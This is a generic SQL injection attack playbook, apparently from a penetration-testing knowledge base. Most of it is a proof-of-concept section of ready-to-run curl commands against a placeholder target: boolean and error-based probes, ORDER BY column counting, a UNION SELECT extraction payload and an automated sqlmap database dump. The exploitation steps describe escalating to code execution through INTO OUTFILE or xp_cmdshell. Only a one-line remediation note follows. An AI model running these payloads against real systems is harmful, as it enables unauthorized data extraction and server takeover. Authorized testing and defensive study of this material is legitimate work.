---
title: SQL Injection (Error-based / UNION / Stacked) General Playbook
cve: None (implementation flaw)
severity: critical
cvss: 9.1
product: Any endpoint with SQL queries
versions: Any
ports: 80, 443
keywords: sqli, sql injection, union, error-based, stacked, sqlmap
entry: Numeric/string parameters
verified: false
sources: Compiled from public sources (implementation flaw class)
---

## Fingerprinting

- Numeric parameter `?id=1` returns details; adding a quote causes an error or page change;
- Sort/filter parameters (`sort=id`) are concatenated into SQL.

## Prerequisites

- Parameter enters SQL without parameterization.

## PoC

```bash
# 1) Boolean/error-based detection
curl -s 'https://target/api/user?id=1' | head -c 100
curl -s "https://target/api/user?id=1'" | head -c 200     # error = possible injection
curl -s "https://target/api/user?id=1%20and%201=1" | head -c 100
curl -s "https://target/api/user?id=1%20and%201=2" | head -c 100   # difference between the two = boolean injection

# 2) UNION data extraction (probe column count first)
for n in 1 2 3 4 5; do
  echo "cols=$n"; curl -s "https://target/api/user?id=1%20order%20by%20$n" | head -c 60; echo
done
curl -s "https://target/api/user?id=-1%20union%20select%201,2,3,4" | head -c 200
# Check: if 2/3 appears on the page = reflected columns exist

# 3) Full automation
sqlmap -u 'https://target/api/user?id=1' --batch --dbs --level 2 --risk 2
```

## Exploitation Steps

1. Confirm via boolean differential first;
2. Probe column count → use UNION to extract database/table names;
3. For RCE, check privileges (MySQL `INTO OUTFILE`, MSSQL `xp_cmdshell`);
4. Evidence: response difference between the two conditions + extracted database names.

## Remediation and Mitigation

- Full parameterized queries; no string concatenation in ORM; least-privilege database accounts.

## References

- OWASP SQL Injection; CWE-89.
